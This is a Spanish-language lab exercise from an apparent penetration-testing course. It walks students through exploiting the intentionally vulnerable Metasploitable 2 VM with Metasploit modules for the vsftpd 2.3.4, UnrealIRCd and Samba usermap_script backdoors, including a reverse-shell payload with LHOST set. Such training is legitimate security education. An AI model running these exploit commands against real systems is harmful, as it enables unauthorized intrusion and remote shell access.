# 🏋️ Ejercicio 02: Explotar Metasploitable 2

**Tiempo:** 60 min · **Blanco:** Metasploitable 2

---

## 🎯 Objetivo

Obtener tu primera sesión con un exploit de Metasploit.

## Paso 1: vsftpd 2.3.4 backdoor

```
use exploit/unix/ftp/vsftpd_234_backdoor
set RHOSTS 192.168.56.X
check
exploit
```

**Responde:**
- ¿Abriste una sesión? Ejecuta `id` y `whoami`: ¿con qué usuario?

## Paso 2: UnrealIRCd

```
use exploit/unix/irc/unreal_ircd_3281_backdoor
set RHOSTS 192.168.56.X
set LHOST 192.168.56.1
set PAYLOAD cmd/unix/reverse
exploit
```

**Responde:**
- ¿Funcionó la shell reversa? ¿Por qué aquí sí necesitas LHOST?

## Paso 3: Samba (usermap_script)

```
use exploit/multi/samba/usermap_script
set RHOSTS 192.168.56.X
set LHOST 192.168.56.1
exploit
```

**Responde:**
- ¿Qué privilegios obtuviste (`id`)?

## Paso 4: Gestiona sesiones

```
background          # o Ctrl+Z
sessions
sessions -i 1
```

**Responde:**
- ¿Cuántas sesiones tienes abiertas? ¿Puedes saltar entre ellas?

## Paso 5: Documenta

**Responde:**
- Para cada exploit: servicio, módulo, payload, privilegios obtenidos.

---

## ✅ Al terminar

- [ ] Obtuve sesiones con tres exploits distintos
- [ ] Entiendo cuándo hace falta LHOST
- [ ] Gestioné varias sesiones

[← msfconsole](01-msfconsole.md) · [Siguiente: Meterpreter →](03-meterpreter-msfvenom.md)